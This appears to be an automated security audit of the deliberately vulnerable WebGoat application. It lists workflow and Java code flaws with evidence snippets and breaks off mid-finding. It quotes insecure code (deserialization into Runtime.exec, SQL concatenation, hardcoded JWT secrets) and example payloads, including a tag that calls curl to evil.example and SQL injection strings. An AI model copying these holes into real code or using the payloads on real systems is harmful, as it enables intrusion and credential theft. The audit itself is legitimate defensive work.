
## .github/workflows/build.yml

### [MEDIUM] Missing explicit `permissions` for GITHUB_TOKEN
- **File**: `.github/workflows/build.yml:13`
- **CWE**: CWE-732
- **Evidence**:
```
jobs:
    pre-commit:
        name: Pre-commit check
        runs-on: ubuntu-latest
```
- **Explanation**: The workflow never declares a top-level or job-level `permissions` block, so the `GITHUB_TOKEN` inherits the repository/organization default (often permissive read/write). Any step or action in the workflow (including third-party actions like `pre-commit/action` and `pre-commit-ci/lite-action`) runs with that token. A compromised or malicious action, or a malicious PR that triggers the workflow, could abuse an over-privileged token to read/write the repository, create releases, or access protected resources. Adding `permissions: contents: read` (or job-scoped equivalents) would enforce least privilege.

### [MEDIUM] Checkout persists credentials by default
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-522
- **Evidence**:
```
-   name: Checkout git repository
    uses: actions/checkout@v7
```
- **Explanation**: `actions/checkout` stores the `GITHUB_TOKEN` in the git config by default (`persist-credentials: true`). Every subsequent step in the job — including third-party actions and any build tooling that shells out to git — can read the token from `.git/config` or the environment. For a `pull_request` workflow that executes untrusted PR code, this widens the blast radius of any step compromise. Setting `persist-credentials: false` (or `persist-credentials: true` only where needed) reduces exposure.

### [MEDIUM] Third-party actions pinned by mutable tag instead of commit SHA
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-829
- **Evidence**:
```
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: `pre-commit/action@v3.0.1` and `pre-commit-ci/lite-action@v1.2.0` (and the `actions/checkout@v7` / `actions/setup-python@v7` tags) are referenced by mutable version tags rather than immutable commit SHAs. If the tag is moved or the action's repository is compromised, the workflow will silently execute attacker-controlled code in a job that has access to the repository and token. Pinning to full commit SHAs (with a comment noting the version) prevents this supply-chain substitution.

### [LOW] `pull_request` workflow runs untrusted PR code with repository context
- **File**: `.github/workflows/build.yml:3`
- **CWE**: CWE-94
- **Evidence**:
```
on:
    pull_request:
        paths-ignore:
            - '.txt'
            - 'LICENSE'
            - 'docs/**'
        branches: [ main ]
```
- **Explanation**: The workflow triggers on `pull_request` and runs `mvn verify` plus pre-commit actions against the PR's code. A malicious PR can modify the build (e.g., `pom.xml`, Maven plugins, or the workflow-adjacent build scripts) to execute arbitrary code in the runner. Combined with the missing `permissions` block and persisted checkout credentials, this gives the PR author a path to abuse the token and repository contents. Using `pull_request_target` is not the fix here (it would be worse); the mitigations are explicit `permissions`, `persist-credentials: false`, SHA-pinned actions, and avoiding secrets in this workflow.

_No vulnerabilities found._

## .github/workflows/release.yml

### [HIGH] Shell command injection via unsanitized `github.ref_name` in release workflow
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: The tag name (`github.ref_name`) is interpolated directly into a `run:` script. Git tag names may contain characters such as `$`, `(`, `)`, `;`, `&`, backticks, etc., so a tag like `v$(curl evil.example/$(id))` or one containing `"; malicious-command; "` would be expanded by the shell before execution. Because this job runs with `contents: write`, an `environment: release`, and later steps log in to Docker Hub with `secrets.DOCKERHUB_TOKEN` and push images, an attacker who can push a tag (or who can influence a tag name) achieves arbitrary code execution in the release pipeline — exfiltrating the Docker Hub token, publishing tampered artifacts/images, and writing to the repository. The same untrusted value is later used unquoted in `mvn ... -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}` (line 30) and in the release/PR metadata.

### [MEDIUM] Third-party actions pinned by mutable tag instead of commit SHA
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
        - name: "Create release"
          uses: softprops/action-gh-release@v3
...
        - name: "Push the changes to new branch"
          uses: devops-infra/action-commit-push@v1.5.0
...
        - name: "Create PR"
          uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: Actions such as `softprops/action-gh-release@v3`, `devops-infra/action-commit-push@v1.5.0`, `devops-infra/action-pull-request@v1.4.0`, `docker/setup-qemu-action@v4.2.0`, `docker/setup-buildx-action@v4`, `docker/login-action@v4.7.0`, and `docker/build-push-action@v7.3.0` are referenced by mutable major/minor tags rather than full commit SHAs. A compromised or re-tagged upstream action would execute arbitrary code in a job that holds `contents: write`, `pull-requests: write`, the release environment, and Docker Hub credentials. Pinning to full-length commit SHAs (with a comment noting the version) would prevent this.

### [LOW] Broad write permissions and release environment not gated by required reviewers
- **File**: `.github/workflows/release.yml:11`
- **CWE**: CWE-732
- **Evidence**:
```
      permissions:
          contents: write
      environment:
        name: release
```
- **Explanation**: The release job grants `contents: write` and runs in the `release` environment, but the workflow itself does not enforce environment protection rules (e.g., required reviewers, wait timers). If the `release` environment lacks required-reviewer protection, any tag push by a collaborator triggers a release that publishes artifacts and pushes Docker images to Docker Hub without human approval. This is a configuration weakness rather than a code flaw; it should be enforced in repository/environment settings.

## Dockerfile

_No vulnerabilities found._

## pom.xml

_No vulnerabilities found._

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [SEVERITY] Remote code execution via insecure deserialization (`readObject` + `Runtime.exec`)
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-78 (OS Command Injection)
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  // unserialize data so taskName and taskAction are available
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: Any attacker who can supply a serialized `VulnerableTaskHolder` (e.g., via a deserialization endpoint, session/cache store, or any path that calls `ObjectInputStream.readObject()` on attacker-controlled bytes) causes the JVM to execute `taskAction` as a process during deserialization. The `startsWith("sleep") || startsWith("ping")` and `length() < 22` guards are weak, easily-bypassed filters (e.g., `ping` with arguments, or any allowed prefix with arguments), not a real authorization boundary, and the command runs with the privileges of the application. This yields arbitrary command execution / RCE in the context of the server process, plus potential denial of service (e.g., `sleep`). The deserialization path must never execute attacker-controlled commands; the object should be treated as inert data and any execution must be gated by explicit, authenticated authorization.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF protection means any state-changing request (e.g., POST /mail, admin actions, form logins) can be triggered cross-site by an attacker using a victim's authenticated session. Combined with cookie-based sessions, this enables forged requests such as mail delivery or account/state changes without the victim's consent.

### [HIGH] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's default headers removes protections such as X-Content-Type-Options, X-Frame-Options/frame-ancestors, Strict-Transport-Security, and Content-Security-Policy. This leaves the app exposed to clickjacking, MIME-sniffing, and other header-dependent attacks.

### [HIGH] Plaintext password encoder (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are stored/compared in plaintext. Anyone with access to the user store (or logs/backups) can read all credentials, and authentication is trivially forgeable. This is a critical authentication weakness.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: All Spring Boot Actuator endpoints (health, metrics, env, beans, heapdump, etc.) are reachable without authentication. Depending on exposure, this leaks internal configuration, environment variables, secrets, and application internals, and may allow sensitive operations.

### [MEDIUM] Unauthenticated POST to /mail endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: Any unauthenticated client can POST to /mail, allowing arbitrary mail delivery/injection into the mailbox system. This can be abused for spam, spoofing, or triggering downstream processing, and undermines the authenticated mailbox model.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Unauthenticated deletion of all mailbox contents
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The `DELETE /mail` endpoint performs a global `deleteAll()` with no authentication or authorization check and no scoping to the caller's mailbox. Any unauthenticated or low-privilege caller can wipe every user's mail, destroying data and breaking lessons that rely on mail delivery.

### [HIGH] Unauthenticated arbitrary email injection / spoofing
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-284 (Improper Access Control) / CWE-306
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The endpoint accepts a fully attacker-controlled `Email` (including `recipient`, `sender`, subject, body) and persists it without verifying the caller is authorized to send mail or that the recipient matches the authenticated user. Anyone can inject arbitrary emails into any user's mailbox, spoofing senders and delivering attacker-controlled content to other users.

### [MEDIUM] Mailbox read/count not scoped to authenticated user when unauthenticated
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:34`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) — weaker variant
- **Evidence**:
```java
  @GetMapping("/mail")
  public ModelAndView mail(Authentication authentication, Model model) {
    String username = (null != authentication) ? authentication.getName() : "anonymous";
    ...
    List<Email> emails = mailboxRepository.findByRecipientOrderByTimeDesc(username);
```
- **Explanation**: When no authentication is present, the code falls back to the literal recipient `"anonymous"` rather than denying access. This is not a cross-user read by itself, but combined with the unauthenticated POST endpoint, an attacker can write mail to the `"anonymous"` mailbox and read it back, and the fallback pattern suggests the endpoint is reachable without a session. The count endpoint (`/mail/count`) has the same fallback.

_Note: This is the WebGoat intentionally-vulnerable training application; the findings above reflect the code as written._

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL injection via unsanitized username in schema creation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a raw SQL statement. Since usernames are attacker-controlled (e.g., via `addUser(username, password)`), a username containing a double-quote and SQL payload (e.g. `x"; DROP SCHEMA ...; --`) breaks out of the quoted identifier and executes arbitrary SQL with the privileges of the DB connection (`authorization dba`). This can lead to schema/data destruction or further exploitation. The username should be validated/allow-listed or the schema name should be safely parameterized/quoted.

### [MEDIUM] Plaintext password storage
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:47`
- **CWE**: CWE-256
- **Evidence**:
```
var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
- **Explanation**: Passwords are stored as-is (the class javadoc notes WebGoat uses `NoOpPasswordEncoder`), so any user record readable via `getAllUsers()` or the repository exposes plaintext credentials. Note this is an intentional design of the WebGoat training application, but it is a concrete weakness if this code is reused outside the training context.

_Note: The plaintext-password behavior is by design in WebGoat (a deliberately vulnerable training app); the schema-creation injection is the concrete exploitable flaw in this file._

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via incomplete verification logic in `verifyAccount`
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287 (Improper Authentication) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
}
```
- **Explanation**: The method only rejects a submission when a *known* question key is present with a *wrong* answer. It never requires the expected keys to be present. An attacker can submit a map with the correct size (2 entries) but arbitrary/unrelated keys (e.g. `{"foo":"bar","baz":"qux"}`), which passes the size check, fails neither `containsKey` guard, and causes the method to return `true` — granting account verification without answering any security question. Additionally, the `userId` parameter is ignored entirely (the store is always read for the hardcoded `verifyUserId`), so verification is not tied to the claimed user. Note this file is part of the WebGoat intentionally-vulnerable training lessons, so the flaw is by design for the lesson; it must not be used as-is in production.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [SEVERITY] HIGH SQL injection via string concatenation in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: The `password_login` request parameter is concatenated directly into the SQL string (and `username_login` is concatenated too, though it is constrained to "Larry"). An attacker can supply a crafted password such as `' OR '1'='1` to alter the query logic and bypass the credential check, or use the injection to extract data from the `challenge_users` table. The `PreparedStatement` is used only as a wrapper; no parameter binding is performed, so it provides no protection. Note this is the intentionally vulnerable challenge in WebGoat, but as written it is a genuine injection flaw.

_Note: This file is part of WebGoat, a deliberately vulnerable training application, so the flaw is by design for the challenge._

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java



## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

_No vulnerabilities found._

Note: this file is part of WebGoat, an intentionally vulnerable training application. The weaknesses visible here (MD5 hashing, `java.util.Random` for secret selection, unsalted hashes, session-stored secrets) are the deliberate lesson content for the "crypto-hashing" exercise, not unintended defects. There is one functional bug — `getSha256` reads session attribute `"sha256"` but writes `"sha256Hash"` (lines 53 vs 57), so the hash is regenerated on every request — but it is not a security vulnerability.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Private key exposed via HTTP endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:49`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
  @RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
  @ResponseBody
  public String getPrivateKey(HttpServletRequest request)
      ...
    return privateKey;
```
- **Explanation**: The endpoint returns the session's RSA private key (PEM) directly in the HTTP response body to any caller that can reach the endpoint. Anyone with access to the endpoint (or who can obtain a session) can retrieve the private key and forge signatures for the corresponding public key. Note: this is the intended behavior of the WebGoat cryptography lesson (it exists to teach signing/verification weaknesses), but as written it is a real, exploitable key-exposure flaw and must not be deployed outside the training environment.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [SEVERITY] Insecure Java deserialization of attacker-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:45`
- **CWE**: CWE-502
- **Evidence**:
```
b64token = token.replace('-', '+').replace('_', '/');

try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is decoded and passed directly to `ObjectInputStream.readObject()` with no allowlist, filter, or type restriction. An attacker can supply a serialized payload that triggers arbitrary deserialization (e.g., gadget chains), leading to remote code execution or other impact. Note: this is the intended, deliberately vulnerable behavior of the OWASP WebGoat training lesson (the `VulnerableTaskHolder` check and timing gates exist to validate the attack), so it is not a defect to fix in the training context — but as a code pattern it is a genuine insecure-deserialization weakness and must never be used in production.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session ID generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:29`
- **CWE**: CWE-330
- **Evidence**:
```
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are built from a single incrementing counter (`++id`) combined with the current epoch-millisecond timestamp, seeded from `java.util.Random` (a non-cryptographic PRNG). An attacker who can observe or guess the current counter value and timestamp can deterministically compute valid session IDs for other users (e.g., by incrementing the observed ID) and hijack authenticated sessions by presenting the guessed ID. The code itself is annotated "weak id value and mechanism", confirming the weakness is intentional in this lesson, but as written it is a real, exploitable session-fixation/hijacking weakness: session IDs are not unpredictable, so authentication state can be forged without any credential knowledge.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — unauthenticated/unauthorized profile modification of arbitrary users
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:51`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint takes `userId` from the URL path and the profile fields from the request body, and applies them to that user's profile without verifying that `userId` matches the authenticated user (`authUserId`). Any authenticated session can PUT to `/IDOR/profile/<any-user-id>` and overwrite another user's profile attributes (color/role), including privilege-relevant fields such as role. Note: this is the intentionally vulnerable lesson code in WebGoat (the comments state the flaw is deliberate for training), so it is not a defect to fix in the training context — but as a review finding, it is a genuine broken-access-control/IDOR weakness.

### [LOW] Null-pointer dereference / unhandled null profile fields
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:60`
- **CWE**: CWE-476 (NULL Pointer Dereference)
- **Evidence**:
```java
if (currentUserProfile.getRole() <= 1
    && currentUserProfile.getColor().equalsIgnoreCase("red")) {
```
- **Explanation**: `currentUserProfile` is constructed from the path variable and populated from the request body; if the submitted profile omits `color` (or `role`), `getColor()`/`getRole()` can be null, causing an NPE at line 60 (and similarly at lines 76 and 93). An attacker can trigger a 500/exception by submitting a profile with missing fields. This is a minor robustness/DoS issue rather than a primary exploit path.

Note: This file is part of WebGoat, an intentionally vulnerable training application; the IDOR is the designed lesson objective, not an accidental defect.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — no horizontal access control on profile lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
```
- **Explanation**: The endpoint takes an arbitrary `userId` path variable and returns that user's profile without verifying that the authenticated session user is authorized to view it. Any authenticated user (e.g., "tom") can request `/IDOR/profile/<other-user-id>` and receive another user's profile data. Note: this is the intentional, documented flaw of the WebGoat IDOR lesson (the code comments and `AssignmentHints` confirm it is a deliberate training target), so it is not a defect to fix in the training application itself — but as a plain code review it is a genuine, exploitable horizontal-access-control bypass. In any non-training deployment, the fix is to enforce a server-side authorization check (e.g., compare the requested `userId` against the authenticated user's identity or an explicit permission) before returning the profile.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The login password and the HS512 signing key are committed in source. Anyone with access to the repository (or the deployed artifact) can authenticate as Jerry and forge/sign arbitrary JWTs, defeating the entire token-based access control in this endpoint.

### [HIGH] Expired JWT accepted for token refresh
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`
- **CWE**: CWE-613
- **Evidence**:
```
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }
```
- **Explanation**: When the access token is expired, the endpoint still extracts the `user` claim from the expired token and, if a valid refresh token is supplied, issues a brand-new access token via `createNewTokens(user)`. Expiry is effectively bypassed: an attacker holding an expired token (and a valid refresh token) can mint fresh tokens indefinitely, defeating the token's lifetime.

### [HIGH] Unsigned (alg=none) JWT accepted by the parser
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-347
- **Evidence**:
```
        Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
        ...
        if ("Tom".equals(user)) {
          if ("none".equals(jwt.getHeader().get("alg"))) {
```
- **Explanation**: The parser is configured with a signing key but the code explicitly handles and rewards tokens whose header `alg` is `none`. An attacker can craft an unsigned JWT with `alg: none` and a `user: Tom` claim; the parser accepts it and the endpoint returns a success result, granting the protected action without any valid signature.

### [MEDIUM] Access token issued with a future `iat`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:71`
- **CWE**: CWE-613
- **Evidence**:
```
              .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
```
- **Explanation**: The token's `iat` is set 10 days in the future, so the token is not valid at issuance and its validity window is effectively shifted/extended. This undermines the intended expiry semantics of the token and can be combined with the refresh flaw above to extend token lifetime beyond the intended period.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

Note: this file is part of WebGoat, an intentionally vulnerable training application, so the weaknesses below are deliberate lesson material rather than defects in a production system. They are still concrete, exploitable weaknesses present in the code as written.

### [MEDIUM] Hardcoded JWT signing secrets in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
```
- **Explanation**: The signing secrets are hardcoded in the source tree and shipped with the application. Anyone with access to the source (or the deployed artifact) can read the secret list, brute-force the five candidates, and forge valid HS256 tokens for any claims (e.g., `username=WebGoat`), bypassing the `/JWT/secret` check entirely.

### [LOW] Weak pseudo-random selection of the signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is a predictable PRNG, and the secret is drawn from a tiny 5-value set. An attacker who can observe or predict the PRNG state (or simply try all five candidates) can determine the active secret and forge tokens.

### [LOW] Claim validation checks presence only, not values
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:65`
- **CWE**: CWE-345
- **Evidence**:
```
        if (!claims.keySet().containsAll(expectedClaims)) {
```
- **Explanation**: The endpoint only verifies that the expected claim names exist; it never validates claim values (e.g., `iss`, `aud`, `exp`, `sub`). A forged token with the right claim names but arbitrary values is accepted as long as the signature verifies, which is the intended lesson behavior but is a real weakness in any non-training context.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC signing key is a hardcoded, publicly visible constant (`"victory"`). Anyone with access to the source (or the deployed artifact) can forge validly-signed JWTs, including tokens with `admin=true`, bypassing the admin-only `resetVotes` endpoint and the user-validation logic in `getVotes`/`vote`.

### [HIGH] Substring-based user validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863
- **Evidence**:
```
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is a plain string `"TomJerrySylvester"`, and `String.contains` performs substring matching. Any substring of that string (e.g. `"Tom"`, `"Jerry"`, `"T"`) is treated as a valid user, so an attacker can log in as a "valid" user without being one. The same flawed check is repeated at lines 144 and 180.

### [MEDIUM] JWT issued in the future with no expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: The token is issued with an `iat` 10 days in the future and no `exp` claim is set. Tokens never expire, so a stolen or forged token remains valid indefinitely; the future `iat` also indicates the token is not properly time-bounded.

### [LOW] Session cookie set without security flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-614
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is created with no `HttpOnly`, `Secure`, or `SameSite` attributes. It is readable from JavaScript (XSS can exfiltrate it) and is sent over plain HTTP and cross-site requests, increasing exposure of the bearer token.

### [LOW] Unhandled ClassCastException on malformed `user` claim
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:143`
- **CWE**: CWE-703
- **Evidence**:
```
String user = (String) claims.get("user");
```
- **Explanation**: Only `JwtException` is caught. A token with a non-string `user` claim (e.g. a number or object) causes a `ClassCastException`, which is uncaught and results in a 500 error / unhandled exception rather than a clean guest/unauthorized response.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL injection via JWT `kid` header in signing-key lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value from the attacker-controlled JWT header is concatenated directly into a SQL query. An attacker who can submit a crafted JWT can inject arbitrary SQL (e.g., `' OR '1'='1` or UNION-based payloads) to read the `jwt_keys` table, extract signing keys, and forge valid tokens. This defeats the JWT signature-verification mechanism and can lead to full account takeover (e.g., impersonating privileged users such as Tom/Jerry). Note this is the intentional flaw of the WebGoat lesson, but it is a genuine, exploitable injection in the code as written.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Hardcoded/logged credential (Base64-encoded password written to logs)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```
  log.info(
      "Password for Admin: {}",
      Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The randomly generated Admin password is written to the application log at startup (Base64 is only encoding, not encryption, so anyone with log access can decode it). An attacker who can read the logs (log aggregation systems, log files, log viewers) can recover the Admin credential and authenticate via the `/LogSpoofing/log-bleeding` endpoint. Note this is the intentional design of the WebGoat "Log Bleeding" training lesson; in a real deployment this must not be done — secrets should never be logged, and the password should be stored/handled without being emitted to logs.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Unsanitized user input reflected in response (potential XSS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-79
